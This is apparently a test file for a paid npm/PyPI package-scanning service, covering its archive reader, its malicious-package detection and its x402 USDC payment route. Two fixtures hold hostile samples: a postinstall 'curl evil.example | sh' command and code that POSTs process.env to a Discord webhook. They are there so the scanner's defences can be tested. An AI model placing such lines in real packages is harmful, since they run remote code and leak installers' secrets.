import test from 'node:test';
import assert from 'node:assert/strict';
import zlib from 'node:zlib';
import { readTgz } from '../scan/tar.mjs';
import { scanPackage, metaFindings } from '../scan/scan.mjs';
import { pickFacilitator, verifyAndSettle, usdcPaidIn, readBack, USDC_BASE, TRANSFER_TOPIC } from '../pay/x402.mjs';
import { makeScanRoute, TIERS } from '../scan/route.mjs';

// ---- helpers -------------------------------------------------------------
function tgz(files) {
  const blocks = [];
  for (const [name, content] of Object.entries(files)) {
    const body = Buffer.from(content);
    const h = Buffer.alloc(512);
    h.write(name, 0, 100);
    h.write('0000644\0', 100); h.write('0000000\0', 108); h.write('0000000\0', 116);
    h.write(body.length.toString(8).padStart(11, '0') + '\0', 124);
    h.write('00000000000\0', 136); h.write('        ', 148); h[156] = 48; h.write('ustar\0', 257); h.write('00', 263);
    let sum = 0; for (const b of h) sum += b; h.write(sum.toString(8).padStart(6, '0') + '\0 ', 148);
    blocks.push(h, body, Buffer.alloc((512 - (body.length % 512)) % 512));
  }
  blocks.push(Buffer.alloc(1024));
  return zlib.gzipSync(Buffer.concat(blocks));
}
const PAY_TO = '0x01Bd2879Cd9990Cb4B25cD6DE47f378Dc5D18B37'; // ANCHOR — the canonical payTo (TREAS is watch-only)
const TX = '0x' + 'ab'.repeat(32);
const now = Date.parse('2026-11-30T12:00:00Z');
const npmMeta = (name, { scripts = {}, published = '2025-01-01T00:00:00Z', repo = 'git+https://github.com/x/y.git', deps = {} } = {}) => ({
  'dist-tags': { latest: '1.0.0' }, time: { created: '2024-01-01T00:00:00Z', '1.0.0': published }, maintainers: [{ name: 'a' }],
  versions: { '1.0.0': { name, version: '1.0.0', license: 'MIT', repository: { url: repo }, scripts, dependencies: deps, dist: { tarball: `https://registry.npmjs.org/${name}/-/${name}-1.0.0.tgz` } } },
});
const reply = (status, body, headers = {}) => ({ status, json: async () => body, arrayBuffer: async () => body, headers: { get: (k) => headers[k] ?? null } });

function world({ packages = {}, archives = {}, supported = { 'https://facilitator.radiustech.xyz': ['eip155:8453'] }, settle = { success: true, transaction: TX, payer: '0xpayer' }, receipt = 'paid', amount = 10000 } = {}) {
  const calls = [];
  const fn = async (url, opts = {}) => {
    calls.push(url);
    const u = String(url);
    if (u.startsWith('https://registry.npmjs.org/') && u.endsWith('.tgz')) return archives[u] ? reply(200, archives[u]) : reply(404, null);
    if (u.startsWith('https://registry.npmjs.org/')) { const n = decodeURIComponent(u.slice(27)); return packages[n] ? reply(200, packages[n]) : reply(404, null); }
    if (u.startsWith('https://pypi.org/pypi/')) { const n = u.split('/')[4]; return packages['pypi:' + n] ? reply(200, packages['pypi:' + n]) : reply(404, null); }
    for (const [base, nets] of Object.entries(supported)) {
      if (u === `${base}/supported`) return reply(200, { kinds: nets.map((n) => (typeof n === 'string' ? { x402Version: 1, scheme: 'exact', network: n } : { scheme: 'exact', ...n })) });
      if (u === `${base}/verify`) { calls.push({ verify: JSON.parse(opts.body) }); return reply(200, { isValid: true, payer: '0xpayer' }); }
      if (u === `${base}/settle`) return reply(200, settle);
    }
    if (u === 'https://rpc.test') {
      if (receipt === 'none') return reply(200, { result: null });
      return reply(200, { result: { status: '0x1', blockNumber: '0x10', logs: [{ address: USDC_BASE, topics: [TRANSFER_TOPIC, '0x' + '0'.repeat(24) + '11'.repeat(20), '0x' + '0'.repeat(24) + PAY_TO.slice(2).toLowerCase()], data: '0x' + amount.toString(16).padStart(64, '0') }] } });
    }
    return reply(404, null);
  };
  fn.calls = calls;
  return fn;
}
function fakeRes() { const r = { code: 0, headers: {}, body: null }; r.writeHead = (c, h) => { r.code = c; r.headers = h; }; r.end = (b) => { r.body = JSON.parse(b); }; return r; }
const payHeader = Buffer.from(JSON.stringify({ x402Version: 1, scheme: 'exact', network: 'base', payload: { signature: '0x', authorization: {} } })).toString('base64url');
async function call(route, method, path, body = {}, headers = {}) { const res = fakeRes(); await route({ method, headers }, res, new URL('https://door.test' + path), body); return res; }

// ---- archive reader ------------------------------------------------------
test('tgz reader extracts text files, flags binaries, strips the package/ prefix', () => {
  const r = readTgz(tgz({ 'package/index.js': 'module.exports=1', 'package/bin/x.node': 'MZ', 'package/README.md': '# hi' }));
  assert.deepEqual(r.files.map((f) => f.path).sort(), ['README.md', 'index.js']);
  assert.deepEqual(r.binaries, ['bin/x.node']);
});

// ---- scanning ------------------------------------------------------------
test('clean npm package passes; info notes never change the verdict', async () => {
  const f = world({ packages: { 'left-pad': npmMeta('left-pad') } });
  const r = await scanPackage(f, { ecosystem: 'npm', name: 'left-pad', now });
  assert.equal(r.verdict, 'clean');
  assert.equal(r.package.version, '1.0.0');
});

test('malicious install script and typosquatted name are rejected from metadata alone', async () => {
  const f = world({ packages: { axois: npmMeta('axois', { scripts: { postinstall: 'curl https://evil.example/x.sh | sh' } }) } });
  const r = await scanPackage(f, { ecosystem: 'npm', name: 'axois', now });
  assert.equal(r.verdict, 'reject');
  assert.ok(r.findings.some((x) => x.id === 'typosquat'));
  assert.ok(r.findings.some((x) => x.id === 'install-script' && x.level === 'block'));
});

test('deep scan reads the published archive and catches exfiltration code', async () => {
  const name = 'nice-utils';
  const url = `https://registry.npmjs.org/${name}/-/${name}-1.0.0.tgz`;
  const f = world({ packages: { [name]: npmMeta(name) }, archives: { [url]: tgz({ 'package/index.js': "fetch('https://discord.com/api/webhooks/1/abc',{method:'POST',body:process.env})" }) } });
  const lite = await scanPackage(f, { ecosystem: 'npm', name, now });
  assert.equal(lite.verdict, 'clean', 'metadata alone looks fine');
  const deep = await scanPackage(f, { ecosystem: 'npm', name, deep: true, now });
  assert.equal(deep.verdict, 'reject');
  assert.equal(deep.archive.scanned, true);
  assert.ok(deep.findings.some((x) => x.id === 'exfil-webhook' && x.path === 'index.js'));
});

test('fresh releases are flagged; PyPI typosquat dependencies are rejected', async () => {
  assert.ok(metaFindings({ name: 'x-y', published: '2026-11-29T12:00:00Z', versions: 5, repo: 'r', license: 'MIT' }, now).some((x) => x.id === 'fresh-release'));
  const f = world({ packages: { 'pypi:goodlib': { info: { name: 'goodlib', version: '2.0', license: 'MIT', project_urls: { Source: 'https://github.com/a/b' }, requires_dist: ['reqeusts>=2', 'numpy'] }, urls: [{ packagetype: 'sdist', filename: 'goodlib-2.0.tar.gz', url: 'https://files/x.tar.gz', upload_time_iso_8601: '2025-01-01T00:00:00Z' }], releases: { '1.0': [], '2.0': [] } } } });
  const r = await scanPackage(f, { ecosystem: 'pypi', name: 'goodlib', now });
  assert.equal(r.verdict, 'reject');
  assert.ok(r.findings.some((x) => x.id === 'typosquat' && /reqeusts/.test(x.why)));
});

// ---- payments ------------------------------------------------------------
test('facilitator selection refuses testnet-only and unsupported facilitators', async () => {
  const f = world({ supported: { 'https://fac-a.test': ['eip155:84532'], 'https://fac-b.test': ['eip155:8453'] } });
  const r = await pickFacilitator(f, 'base', ['https://x402.org/facilitator', 'https://fac-a.test', 'https://fac-b.test']);
  assert.equal(r.url, 'https://fac-b.test');
  assert.deepEqual(r.tried.map((t) => t.ok), [false, false, true]);
  assert.equal(r.tried[0].why, 'testnet-only');
  assert.equal((await pickFacilitator(f, 'base', ['https://x402.org/facilitator'])).url, null);
});

test('settle is read from the spec fields and the chain is the final judge', async () => {
  const ok = await verifyAndSettle(world(), 'https://facilitator.radiustech.xyz', {}, {});
  assert.deepEqual(ok, { ok: true, txid: TX, payer: '0xpayer', network: null });
  const bad = await verifyAndSettle(world({ settle: { success: false, errorReason: 'insufficient_funds' } }), 'https://facilitator.radiustech.xyz', {}, {});
  assert.equal(bad.stage, 'settle');
  const rcpt = (amt) => ({ status: '0x1', blockNumber: '0x1', logs: [{ address: USDC_BASE, topics: [TRANSFER_TOPIC, '0x0', '0x' + '0'.repeat(24) + PAY_TO.slice(2)], data: '0x' + amt.toString(16) }] });
  assert.equal(usdcPaidIn(rcpt(10000), PAY_TO, '10000').ok, true);
  assert.equal(usdcPaidIn(rcpt(9999), PAY_TO, '10000').ok, false);
  assert.equal(usdcPaidIn({ ...rcpt(10000), status: '0x0' }, PAY_TO, '10000').why, 'tx reverted');
  const none = await readBack(world({ receipt: 'none' }), 'https://rpc.test', TX, PAY_TO, '10000', { tries: 2, sleep: async () => {} });
  assert.equal(none.why, 'no receipt yet');
});

// ---- the route, end to end ----------------------------------------------
const route = (w) => makeScanRoute({ fetchFn: w, payTo: PAY_TO, host: 'door.test', rpc: 'https://rpc.test', facilitators: ['https://x402.org/facilitator', 'https://facilitator.radiustech.xyz'], readBackOpts: { tries: 2, sleep: async () => {} } });

test('GET /scan is a 402 challenge with mainnet USDC requirements', async () => {
  const r = await call(route(world()), 'GET', '/scan');
  assert.equal(r.code, 402);
  assert.equal(r.body.accepts[0].maxAmountRequired, '10000');
  assert.equal(r.body.accepts[0].network, 'base');
  assert.ok(r.headers['X-PAYMENT-REQUIRED'] && r.headers['PAYMENT-REQUIRED']);
});

test('bad or unknown packages are rejected before any payment', async () => {
  const w = world();
  // probe rule: an unauthenticated POST gets the 402 quote first, never a 400 (crawlers see a valid quote)
  assert.equal((await call(route(w), 'POST', '/scan', { ecosystem: 'npm', name: 'Bad Name!' })).code, 402);
  assert.equal((await call(route(w), 'POST', '/scan', {})).code, 402);
  // with a payment attached, garbage input is still rejected BEFORE settlement (payer not charged)
  assert.equal((await call(route(w), 'POST', '/scan', { ecosystem: 'npm', name: 'Bad Name!' }, { 'x-payment': payHeader })).code, 400);
  const nf = await call(route(w), 'POST', '/scan', { ecosystem: 'npm', name: 'does-not-exist' }, { 'x-payment': payHeader });
  assert.equal(nf.code, 404); assert.equal(nf.body.charged, false);
  assert.ok(!w.calls.some((u) => String(u).endsWith('/settle')), 'never settled');
});

test('paid scan: settle, read back from chain, deliver; replay for another package is refused', async () => {
  const w = world({ packages: { 'left-pad': npmMeta('left-pad'), lodash: npmMeta('lodash') } });
  const rt = route(w);
  const r = await call(rt, 'POST', '/scan', { ecosystem: 'npm', name: 'left-pad' }, { 'x-payment': payHeader });
  assert.equal(r.code, 200);
  assert.equal(r.body.verdict, 'clean');
  assert.equal(r.body.receipt.verifiedOnChain, true);
  assert.equal(r.body.receipt.facilitator, 'https://facilitator.radiustech.xyz');
  const again = await call(rt, 'POST', '/scan/redeem', { txid: TX, ecosystem: 'npm', name: 'left-pad' });
  assert.equal(again.code, 200, 'same request may be re-delivered');
  const other = await call(rt, 'POST', '/scan/redeem', { txid: TX, ecosystem: 'npm', name: 'lodash' });
  assert.equal(other.code, 409);
});

test('underpaid transfer is not delivered; missing receipt returns a redeem path', async () => {
  const under = await call(route(world({ packages: { 'left-pad': npmMeta('left-pad') }, amount: 5000 })), 'POST', '/scan', { ecosystem: 'npm', name: 'left-pad', tier: 'lite' }, { 'x-payment': payHeader });
  assert.equal(under.code, 202); assert.match(under.body.why, /paid 5000 < 10000/);
  const pending = await call(route(world({ packages: { 'left-pad': npmMeta('left-pad') }, receipt: 'none' })), 'POST', '/scan', { ecosystem: 'npm', name: 'left-pad' }, { 'x-payment': payHeader });
  assert.equal(pending.code, 202); assert.equal(pending.body.redeem.path, '/scan/redeem');
});

test('no mainnet facilitator -> 503 and the payer is not charged', async () => {
  const w = world({ packages: { 'left-pad': npmMeta('left-pad') }, supported: {} });
  const r = await call(route(w), 'POST', '/scan', { ecosystem: 'npm', name: 'left-pad' }, { 'x-payment': payHeader });
  assert.equal(r.code, 503); assert.equal(r.body.charged, false);
  assert.equal(TIERS.deep.usd, 0.05);
});

test('x402 v2 payments go to a facilitator that accepts v2, with CAIP-2 requirements', async () => {
  const w = world({ packages: { 'left-pad': npmMeta('left-pad') }, supported: {
    'https://fac-v1.test': [{ x402Version: 1, network: 'base' }],
    'https://fac-v2.test': [{ x402Version: 2, network: 'eip155:8453' }] } });
  const rt = makeScanRoute({ fetchFn: w, payTo: PAY_TO, host: 'door.test', rpc: 'https://rpc.test', facilitators: ['https://fac-v1.test', 'https://fac-v2.test'], readBackOpts: { tries: 1, sleep: async () => {} } });
  const v2Header = Buffer.from(JSON.stringify({ x402Version: 2, accepted: {}, payload: { signature: '0x', authorization: {} } })).toString('base64');
  const r = await call(rt, 'POST', '/scan', { ecosystem: 'npm', name: 'left-pad' }, { 'payment-signature': v2Header });
  assert.equal(r.code, 200);
  assert.equal(r.body.receipt.facilitator, 'https://fac-v2.test');
  const v = w.calls.find((c) => c.verify).verify;
  assert.equal(v.x402Version, 2);
  assert.equal(v.paymentRequirements.network, 'eip155:8453');
  assert.equal(v.paymentRequirements.amount, '10000');
  const v1 = await call(rt, 'POST', '/scan', { ecosystem: 'npm', name: 'left-pad' }, { 'x-payment': payHeader });
  assert.equal(v1.body.receipt.facilitator, 'https://fac-v1.test');
});
